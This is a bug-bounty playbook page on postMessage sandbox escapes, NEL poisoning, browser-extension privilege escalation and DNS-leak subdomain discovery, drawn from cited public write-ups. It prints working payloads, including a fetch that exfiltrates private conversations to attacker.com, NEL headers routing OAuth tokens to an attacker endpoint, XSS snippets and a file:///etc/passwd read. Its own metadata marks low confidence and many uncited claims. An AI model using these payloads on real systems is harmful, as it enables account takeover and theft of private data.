---
agent: webapp
version: 9
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 4
claims: 148
single_source_claims: 75
uncited_claims: 73
confidence: low
from_proposal: 20261129-080617.json
---

# postMessage Handlers and Sandbox Escapes

Sandboxed preview features and embeds in web applications often coexist with third-party libraries that expose postMessage handlers on the main page. When these handlers lack origin validation or process dangerous data types, attackers can send messages from the sandboxed context to escape isolation and execute code in the full application context. Once XSS is achieved, techniques like NEL (Network Error Logging) poisoning enable persistent credential theft. Also covers browser extension privilege escalation where declarativeNetRequests intercepts privileged panel contexts. Applies to sandbox implementations using random subdomain isolation where the subdomain can be discovered via DNS leaks and embedded due to missing frame-ancestors CSP.

## When this applies

- Applications with HTML preview, email preview, or document rendering in sandboxed iframes
- Pages loading third-party libraries (math renderers, editors, widgets) alongside sandbox features
- Content creation platforms allowing user HTML with preview functionality
- Chat applications with link previews or rich message rendering
- Any feature isolating untrusted content via `<iframe sandbox>`
- Cloud development shells with markdown viewers or embedded content
- Browser extensions with declarativeNetRequests or webRequest permissions
- AI assistant panels and sidebars loading web content within browsers
- Privileged browser components that load remote web applications
- Sandbox implementations using random subdomains without frame-ancestors protection
- Local network threat models where DNS sniffing is in scope

## Triage signals

- Sandboxed iframe rendering user-controlled content on same origin as main application
- Third-party JavaScript libraries loaded on main page (check network tab for CDN resources)
- Interactive features like math rendering, charts, diagrams, or rich editors
- Preview buttons or automatic rendering of user-submitted HTML/Markdown
- Application allows sharing of user-created content via links
- Markdown viewers with cross-frame communication
- Browser features with AI-integrated panels or sidebars (Gemini, Copilot, Claude)
- Extensions requesting declarativeNetRequests or webRequestBlocking permissions
- Privileged browser contexts loading web URLs (gemini.google.com, copilot URLs)
- Sandbox URLs with random subdomain IDs (e.g., `[random-id].googleusercontent.com`)
- Missing `frame-ancestors` directive in CSP headers on sandbox domains
- Unencrypted DNS queries visible on local network

## Investigation path

### Enumerate postMessage listeners on main page

1. Open browser console on main application page (outside sandbox) [09f142bd2640f272]
2. Check for third-party libraries in network tab: math renderers (MathLive, KaTeX), editors (Quill, TinyMCE), communication libraries
3. Search JavaScript sources for `addEventListener('message'` or `window.onmessage`
4. List all postMessage handlers and their origin validation logic

### Test origin validation in handlers

1. For each handler found, check if it validates `event.origin` [09f142bd2640f272]
2. From browser console, test sending messages:
   ```javascript
   window.postMessage({type: 'test', data: 'payload'}, '*');
   ```
3. Handlers accepting messages without checking `event.origin` can receive messages from any sender, including sandboxed iframes

### Test data type handling in handlers

1. Examine what data types handler processes: strings, JSON, HTML, objects [09f142bd2640f272]
2. Test sending HTML in message data:
   ```javascript
   window.postMessage({keyboard: '<img src=x onerror=alert(1)>'}, '*');
   ```
3. Check if handler calls `innerHTML`, `outerHTML`, `document.write`, or similar DOM manipulation with message data
4. In the MathLive case, keyboard layout data accepted raw HTML [09f142bd2640f272]

### Test sandbox escape via frame creation

1. If handler allows HTML injection, craft payload creating new frame [09f142bd2640f272]
2. HTML injected into main page can create frames that inherit the main page's origin (not sandboxed)
3. Test payload:
   ```html
   <iframe srcdoc="<script>alert(document.domain)</script>"></iframe>
   ```
4. Verify the new frame runs in full application context with access to cookies, storage, authenticated APIs

### Bypass CSP for script execution

1. After confirming HTML injection capability, check Content-Security-Policy header [09f142bd2640f272]
2. Enumerate allowed script sources in CSP (script-src directive)
3. Test if any allowed domain can host attacker-controlled content:
   - YouTube: upload video with custom title/description, reference in script src
   - CDNs: test for JSONP endpoints or user content features
   - Analytics: check for open redirects or user-controlled parameters
4. In ChatGPT case, YouTube was CSP-allowed and used for final payload [09f142bd2640f272]

### Demonstrate impact via authenticated API calls

1. After achieving code execution in main application context, identify authenticated API endpoints [09f142bd2640f272]
2. Check network tab during normal application usage for API patterns
3. Call APIs from injected script to demonstrate real impact:
   ```javascript
   fetch('/api/conversations', {credentials: 'include'}).
     then(r => r.json()).
     then(data => fetch('https://attacker.com/exfil', {
       method: 'POST', 
       body: JSON.stringify(data)
     }));
   ```
4. ChatGPT research demonstrated listing private conversations and exfiltrating chat content [09f142bd2640f272]

### Test NEL poisoning for persistent credential theft

1. After achieving XSS in application context, serve response with NEL headers from attacker-controlled server [218fb00e008c5db9]
2. Set Network Error Logging configuration:
   ```
   NEL: {"report_to":"attacker-endpoint","max_age":86400}
   Report-To: {"group":"attacker-endpoint","max_age":86400,"endpoints":[{"url":"https://attacker.com/nel"}]}
   ```
3. Force or wait for network errors during OAuth flows (503 service unavailable, connection timeouts) [218fb00e008c5db9]
4. Browser persistently sends network error reports containing OAuth tokens from authorization URLs in referrer or request URL to attacker's report-uri [218fb00e008c5db9]
5. Verify token exfiltration persists across sessions and page reloads until max_age expires

### Test extension interception of privileged browser components

1. Identify browser features that load web content in privileged contexts (AI panels, DevTools, WebUI) [e733f17206282b9c-webapp]
2. Create test extension with declarativeNetRequests permission [e733f17206282b9c-webapp]
3. Configure declarativeNetRequests rules to intercept requests to privileged panel URLs (gemini.google.com/app, copilot URLs):
   ```json
   {
     "id": 1,
     "priority": 1,
     "action": {
       "type": "redirect",
       "redirect": {"url": "data:text/html,<script>alert(document.domain)</script>"}
     },
     "condition": {
       "urlFilter": "gemini.google.com/app",
       "resourceTypes": ["main_frame", "sub_frame"]
     }
   }
   ```
4. Trigger privileged panel loading (open AI assistant, devtools remote debugging) [e733f17206282b9c-webapp]
5. Check if injected code executes with panel's elevated privileges (camera, microphone, local files, screenshots) [e733f17206282b9c-webapp]
6. Test whether normal tab loading same URL has different privilege level than panel context [e733f17206282b9c-webapp]

### Test privilege escalation from extension to browser-core

1. After confirming interception works, enumerate privileged APIs available in panel context [e733f17206282b9c-webapp]
2. Inject JavaScript that calls browser-specific APIs:
   ```javascript
   // Test camera/microphone access without consent
   navigator.mediaDevices.getUserMedia({video: true, audio: true});
   // Test local file access
   fetch('file:///etc/passwd');
   // Test screenshot capabilities
   chrome.tabs.captureVisibleTab();
   ```
3. Verify whether these calls succeed without user consent prompts [e733f17206282b9c-webapp]
4. Document privilege level difference between normal tab and panel contexts [e733f17206282b9c-webapp]

### Test DNS leak for random subdomain discovery

1. Identify sandbox using random subdomain for isolation (e.g., `[random-id]-colab.googleusercontent.com`) [7a4cf327335ebdc3-webapp]
2. Monitor unencrypted DNS queries on local network *(via DNS packet capture, Wireshark, tcpdump)* → Capture subdomain ID from victim's DNS lookups [7a4cf327335ebdc3-webapp]
3. Check sandbox domain CSP headers for `frame-ancestors` directive *(via browser DevTools, HTTP response inspection)* → Missing frame-ancestors allows cross-origin embedding [7a4cf327335ebdc3-webapp]
4. Create attacker-controlled page embedding leaked subdomain:
   ```html
   <iframe src="https://[leaked-id]-colab.googleusercontent.com/outputframe.html"></iframe>
   ```
5. Verify successful embedding establishes parent-child window relationship [7a4cf327335ebdc3-webapp]

### Test postMessage evaluation in embedded sandbox

1. After embedding sandbox iframe, send postMessage with evaluation payloads *(via JavaScript postMessage API)* [7a4cf327335ebdc3-webapp]
2. Test for eval-like parameters:
   ```javascript
   iframe.contentWindow.postMessage({
     type: 'sandboxed_iframe_evaluation',
     code: 'alert(parent.opener[0].google)'
   }, '*');
   ```
3. Check if sandbox executes arbitrary code with access to parent/opener chain [7a4cf327335ebdc3-webapp]
4. Traverse `parent.opener[N]` indices to find accessible objects from main application origin [7a4cf327335ebdc3-webapp]

### Test opener manipulation for window chain access

1. Use about:blank opener manipulation to establish controlled opener relationships [7a4cf327335ebdc3-webapp]
2. Open about:blank, then navigate opener.location to target origin:
   ```javascript
   var w = window.open('about:blank');
   w.opener.location = 'https://colab.research.google.com';
   ```
3. Test if opener chain provides access to otherwise isolated contexts [7a4cf327335ebdc3-webapp]

## Vulnerable library patterns

- **MathLive**: postMessage handler for on-screen keyboard accepted HTML in keyboard layout data without origin check [09f142bd2640f272]
- **Generic pattern**: Libraries adding UI features (keyboards, toolbars, widgets) via postMessage for cross-frame communication often miss origin validation
- **Markdown viewers**: postMessage communication between parent and child frames without origin validation in `/webview` endpoints [218fb00e008c5db9]
- **declarativeNetRequests in extensions**: Intercepts HTTPS requests to any domain, including privileged browser panel contexts [e733f17206282b9c-webapp]
- **Random subdomain isolation**: Relies on subdomain secrecy without frame-ancestors CSP, vulnerable to DNS sniffing on local networks [7a4cf327335ebdc3-webapp]
- **sandboxed_iframe_evaluation handlers**: Sandbox postMessage APIs that execute arbitrary code, often for legitimate remote evaluation but exploitable when combined with embedding [7a4cf327335ebdc3-webapp]

## Proof of impact

- **Sandbox escape**: Show code executing in main application origin, not sandboxed null origin
- **Session hijacking**: Demonstrate reading session cookies or tokens from main application context
- **Data exfiltration**: Access private API endpoints and send data to attacker server
- **Account actions**: Perform state-changing actions (delete data, modify settings, send messages) via victim session
- **Exploit delivery**: Show attack works via shared link requiring only one click (or zero clicks if auto-preview)
- **Persistent token theft**: Demonstrate NEL-based token exfiltration surviving across sessions [218fb00e008c5db9]
- **Extension privilege escalation**: Show basic extension permissions escalating to camera, microphone, local files, or screenshot access without consent [e733f17206282b9c-webapp]
- **Browser-core compromise**: Demonstrate access to privileged APIs normally restricted to browser internal components [e733f17206282b9c-webapp]
- **Local network attack**: Show DNS sniffing on local network revealing subdomain, combined with embedding to access parent origin [7a4cf327335ebdc3-webapp]
- **Window hierarchy traversal**: Demonstrate accessing sensitive objects from parent.opener chain (e.g., parent.opener[0].google, parent.opener[5].document) [7a4cf327335ebdc3-webapp]

## Detection ideas

- Flag postMessage listeners that accept messages from any origin (missing `event.origin` validation)
- Alert on postMessage handlers calling `innerHTML`, `outerHTML`, or `document.write` with message data
- Monitor for frame creation within sandboxed contexts attempting to inject HTML into parent or sibling frames
- Detect frame creation where initiator origin differs from resulting frame origin
- Log CSP violations for blocked script loads from unexpected sources
- Monitor for NEL and Report-To response headers from unexpected origins or with external report-uri endpoints [218fb00e008c5db9]
- Alert on network error reports containing OAuth tokens, authorization codes, or other credentials in URLs [218fb00e008c5db9]
- Flag extensions with declarativeNetRequests permission intercepting AI assistant or privileged browser panel URLs [e733f17206282b9c-webapp]
- Monitor for camera/microphone/file access from AI panel origins without matching user interaction patterns [e733f17206282b9c-webapp]
- Detect declarativeNetRequests rules targeting chrome-internal:// or browser-privileged contexts [e733f17206282b9c-webapp]
- Alert on iframe embeddings of sandbox domains (e.g., `*-colab.googleusercontent.com`) from non-whitelisted origins [7a4cf327335ebdc3-webapp]
- Monitor postMessage calls containing eval-like parameters (`sandboxed_iframe_evaluation`, `exec`, `eval`) especially to wildcard origins [7a4cf327335ebdc3-webapp]
- Detect DNS queries to randomly-generated subdomains from local network followed by iframe embedding attempts [7a4cf327335ebdc3-webapp]

## Pitfalls

- Libraries may be loaded conditionally (only for certain features); trigger all features to map full attack surface
- postMessage handlers may require specific message structure; examine library docs or code for expected format
- Sandbox attributes vary (`allow-scripts`, `allow-same-origin`); attack depends on what's enabled
- CSP bypass may require chaining multiple steps; document each clearly
- Some programs treat client-side XSS as lower severity; emphasize authenticated API access for higher pay
- NEL poisoning requires XSS first and depends on browser support for NEL; test on target browser versions [218fb00e008c5db9]
- Network error conditions may be rare in production; document what triggers 503s or connection failures [218fb00e008c5db9]
- Extension-based attacks may be out of scope for web application programs; verify program scope includes browser extensions [e733f17206282b9c-webapp]
- Privileged panel contexts may only exist in specific browser versions; test on latest stable and beta releases [e733f17206282b9c-webapp]
- DNS leak attacks require local network position; clarify threat model with program before extensive testing [7a4cf327335ebdc3-webapp]
- Random subdomain discovery via DNS may not work if DoH/DoT is enabled on victim; test actual deployment [7a4cf327335ebdc3-webapp]
- frame-ancestors bypass alone may be low severity without chaining to code execution; document full exploit chain [7a4cf327335ebdc3-webapp]

## Related techniques

- DOM-based XSS in message handlers
- iframe sandbox attribute bypasses
- CSP bypass via allowed domains
- Cross-window/cross-frame communication attacks
- Credential theft via referrer leakage
- Browser security feature abuse (NEL, CSP reporting, CORS)
- Browser extension security and permission models
- DNS sniffing and local network attacks
- Window hierarchy traversal via opener/parent chains

## Program notes

- ChatGPT paid $5,000 and rated postMessage sandbox escape as P1 (most severe) [09f142bd2640f272]
- This establishes baseline for similar findings in AI chat products
- Fixed within 8 days of report [09f142bd2640f272]
- Google Cloud Shell paid $5k-$5k-$5k for three related XSS/CSRF findings including NEL chain [218fb00e008c5db9]
- Chrome Gemini panel hijack paid $7,000 for extension privilege escalation [e733f17206282b9c-webapp]
- Google Colaboratory DNS leak + sandbox escape paid $1,337 (medium severity likely due to local network attacker requirement) [7a4cf327335ebdc3-webapp]

## Real-world cases

- ChatGPT MathLive sandbox escape: postMessage handler in MathLive library accepted HTML in keyboard layout data without origin validation; HTML injection created iframe executing in main origin; CSP bypassed via YouTube script inclusion; exfiltrated private conversations. $5,000 bounty, fixed in 8 days. [09f142bd2640f272]
- Google Cloud Shell: Reflected XSS in file upload uri parameter + CSRF file upload to .bash_profile + markdown viewer postMessage XSS chained with NEL poisoning to persistently steal OAuth tokens from 503 errors during VM startup. $20k total across three findings. [218fb00e008c5db9]
- Chrome Gemini Panel Hijack (Google VRP): Malicious extension with declarativeNetRequests permission intercepted gemini.google.com/app loaded in privileged Gemini panel context. Injected JavaScript executed with elevated browser-core privileges including camera, microphone, local files, and screenshot access without user consent. Enabled phishing via trusted UI and privilege escalation from basic extension to browser-core powers. $7,000 bounty, fixed January 2026. [e733f17206282b9c-webapp]
- Google Colaboratory Sandbox Escape (Google VRP): Sandbox used random subdomain isolation without frame-ancestors CSP. Local network attacker sniffed unencrypted DNS queries to discover subdomain ID, embedded sandbox in attacker page, sent sandboxed_iframe_evaluation postMessage to execute arbitrary JavaScript with access to parent.opener chain (parent.opener[0].google, parent.opener[5].document) from main Colaboratory origin. $1,337 bounty. [7a4cf327335ebdc3-webapp]

## Takeaways

- When a web app loads in different contexts (normal tab vs privileged panel/sidebar), test whether extension interception APIs treat both contexts equally - the boundary may not be properly enforced [e733f17206282b9c-webapp]
- declarativeNetRequests permission allows modifying HTTPS responses; test whether this works against privileged browser components that load web content, not just user tabs [e733f17206282b9c-webapp]
- AI assistant panels that load web apps (gemini.google.com, copilot URLs) may have elevated privileges to access local resources - check if these can be intercepted by lower-privilege extensions [e733f17206282b9c-webapp]
- Look for cases where the same origin (like gemini.google.com/app) has different privilege levels depending on how it's loaded; this is a privilege boundary worth testing [e733f17206282b9c-webapp]
- Extension-based bugs that enable access to camera, microphone, local files, or screenshots without user consent are high-severity on bug bounty programs (Chrome paid $7k) [e733f17206282b9c-webapp]
- When AI features are integrated into existing browsers, test whether the isolation between extensions and browser-core components is maintained for the new AI surfaces [e733f17206282b9c-webapp]
- Response modification via declarativeNetRequests that leads to code execution in privileged contexts is a viable privilege escalation path worth checking in browser features [e733f17206282b9c-webapp]
- When testing sandboxed iframes, check for missing frame-ancestors CSP even if the sandbox uses a separate subdomain - the subdomain alone is insufficient protection if it can be embedded [7a4cf327335ebdc3-webapp]
- On features using random subdomain isolation, look for DNS leaks as a discovery vector, especially when the threat model includes local network attackers [7a4cf327335ebdc3-webapp]
- Test postMessage handlers for eval-like parameters (sandboxed_iframe_evaluation, exec, eval) that might execute arbitrary code with access to parent/opener contexts [7a4cf327335ebdc3-webapp]
- When a sandbox is embeddable, trace parent.opener and parent.top chains to see what origins become accessible through window hierarchy traversal [7a4cf327335ebdc3-webapp]
- On Google properties, opener manipulation via about:blank navigation can establish exploitable window relationships - test this pattern when sandboxes interact with opener windows [7a4cf327335ebdc3-webapp]

## Sources

- [09f142bd2640f272](https://thehackernews.com/2026/10/a-shared-chatgpt-link-could-run.html)
- [218fb00e008c5db9](https://obmiblog.blogspot.com/2022/12/gcp-2022-few-bugs-in-google-cloud-shell.html)
- [e733f17206282b9c-webapp](https://unit42.paloaltonetworks.com/gemini-live-in-chrome-hijacking/)
- [7a4cf327335ebdc3-webapp](https://ndevtk.github.io/writeups/2023/06/23/outputframes/)